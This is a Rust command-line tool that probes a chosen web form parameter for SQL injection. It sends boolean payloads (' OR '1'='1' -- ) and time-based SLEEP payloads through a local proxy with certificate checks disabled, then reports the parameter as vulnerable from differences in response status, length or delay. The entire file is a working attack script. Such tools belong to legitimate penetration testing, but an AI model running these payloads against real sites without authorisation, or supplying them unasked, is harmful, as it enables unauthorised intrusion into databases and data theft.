use reqwest::{Client, Proxy, Response};
use std::time::{Duration, Instant};
use std::env;
use std::collections::HashMap;
use anyhow::{anyhow, Result};
use tokio;

async fn send_request(
    client: &Client, 
    url: &str, 
    form_map: &HashMap<String, String>
) -> (Result<Response, reqwest::Error>, Duration) {
    let start = Instant::now();
    let resp = client.post(url).form(form_map).send().await;
    let elapsed = start.elapsed();
    (resp, elapsed)
}

#[tokio::main]
async fn main() -> Result<()> {
    
    let mut args: Vec<String> = env::args().collect();
    if args.len() < 3 {
        eprintln!("Usage: {} <url> <param_to_test> [other_field=val ...]", args[0]);
        std::process::exit(2); 
    }    
    let url = args[1].clone();
    let target_param = args[2].clone();

    let mut form: HashMap<String, String> = HashMap::new();
    for kv in args.drain(3..) {
        if let Some(eq) = kv.find('=') {
            let k = kv[..eq].to_string();
            let v = kv[eq+1..].to_string();
            form.insert(k, v);
        }
    }

    let proxy_url = "http://127.0.0.1:8080";

    let client = Client::builder()
        .timeout(Duration::from_secs(15))
        .proxy(Proxy::all(proxy_url)?) 
        .danger_accept_invalid_certs(true)
        .build()?;

    println!("[*] Target: {}", url);
    println!("[*] Testing parameter: {}", target_param);
    println!("[*] Proxy: {}", proxy_url);
    println!();
    
    let benign = "normalvalue";

    let payload_true = "' OR '1'='1' -- ";
    let payload_false = "' OR '1'='2' -- ";

    let time_payload = "' OR IF(1, SLEEP(5), 0) -- ";
    let time_payload_control = "' OR IF(1, SLEEP(0), 0) -- "; 

    let mut baseline_form = form.clone();
    baseline_form.insert(target_param.clone(), benign.to_string());
    println!("[*] Sending baseline request...");
    
    let (baseline_resp_res, baseline_time) = send_request(&client, &url, &baseline_form).await;
    let (baseline_status, baseline_text) = match baseline_resp_res {
        Ok(r) => {
            let s = r.status();
            let t = r.text().await.unwrap_or_else(|_| "<failed to read body>".to_string()); 
            (s, t)
        }
        Err(e) => {
            return Err(anyhow!("Baseline request failed: {}", e)); 
        }
    };
    println!("  baseline status: {} time: {:.3}s    body_len: {}", baseline_status, baseline_time.as_secs_f64(), baseline_text.len());

    let mut true_form = form.clone();
    true_form.insert(target_param.clone(), payload_true.to_string());
    println!("[*] Sending boolean-TRUE payload...");
    
    let (true_resp_res, true_time) = send_request(&client, &url, &true_form).await;
    let (true_status, true_text) = match true_resp_res {
        Ok(r) => {
            let s = r.status();
            let t = r.text().await.unwrap_or_else(|_| "<failed to read body>".to_string());
            (s, t)
        }
        Err(e) => {
            println!("  boolean-TRUE request failed: {}", e);
            (reqwest::StatusCode::INTERNAL_SERVER_ERROR, "<error>".to_string()) 
        }
    };
    println!("  true status: {} time: {:.3}s body_len: {}", true_status, true_time.as_secs_f64(), true_text.len());

    let mut false_form = form.clone();
    false_form.insert(target_param.clone(), payload_false.to_string());
    println!("[*] Sending boolean-FALSE payload...");
    
    let (false_resp_res, false_time) = send_request(&client, &url, &false_form).await;
    let (false_status, false_text) = match false_resp_res {
        Ok(r) => {
            let s = r.status();
            let t = r.text().await.unwrap_or_else(|_| "<failed to read body>".to_string());
            (s, t)
        }
        Err(e) => {
            println!("  boolean-FALSE request failed: {}", e);
            (reqwest::StatusCode::INTERNAL_SERVER_ERROR, "<error>".to_string())
        }
    };
    println!("  false status: {} time: {:.3}s body_len: {}", false_status, false_time.as_secs_f64(), false_text.len());

    let mut boolean_vuln = false;

    if true_status != false_status {
        println!("[+] Status differs between true and false payloads: {} vs {}", true_status, false_status);
        boolean_vuln = true;
    }

    let len_baseline = baseline_text.len() as isize;
    let len_true = true_text.len() as isize;
    let len_false = false_text.len() as isize;

    let diff_true_false = (len_true - len_false).abs();

    let threshold = len_baseline.abs() / 10 + 5; 

    if diff_true_false > threshold {
        println!("[+] Significant body length difference between true and false payloads: {} bytes (Threshold: {})", diff_true_false, threshold);
        boolean_vuln = true;
    } 
 
    if boolean_vuln {
        println!("\n[!!!] Parameter '{}' est **VULNERABLE** à l'injection SQL basée sur les booléens", target_param);
    } else {
        println!("\n[*] Aucune différence forte basée sur les booléens n'a été détectée.");
    }

    println!("\n-----------------------------------------------------------------------");

    println!("[*] Test du payload basé sur le temps (SLEEP) - attendez un délai si vulnérable");

    let mut time_form = form.clone();
    time_form.insert(target_param.clone(), time_payload.to_string());
    
    let (time_resp_res, time_elapsed) = send_request(&client, &url, &time_form).await;

    let mut ctrl_form = form.clone();
    ctrl_form.insert(target_param.clone(), time_payload_control.to_string());
    
    let (ctrl_resp_res, ctrl_elapsed) = send_request(&client, &url, &ctrl_form).await;

    let time_result = match time_resp_res {
        Ok(r) => {
            println!("  time-payload status: {} time: {:.3}s", r.status(), time_elapsed.as_secs_f64());
            true
        },
        Err(e) => {
            println!("  time-payload request failed: {}", e);
            false
        }
    };

    let ctrl_result = match ctrl_resp_res {
        Ok(_) => {
            println!("  control-payload time: {:.3}s", ctrl_elapsed.as_secs_f64());
            true
        },
        Err(e) => {
            println!("  control-payload request failed: {}", e);
            false
        }
    };

    if time_result && ctrl_result {
        let time_diff = time_elapsed.as_secs_f64() - ctrl_elapsed.as_secs_f64();

        if time_diff > 3.0 { 
            println!("\n[!!!] Injection SQL basée sur le temps **VULNERABLE** (délai observé: {:.3}s).", time_diff);
        } else {
             println!("\n[*] Aucun délai significatif n'a été observé.");
        }
    } else {
        println!("\n[*] Le test basé sur le temps n'a pas pu être exécuté entièrement (échec de la requête).");
    }

    Ok(())
}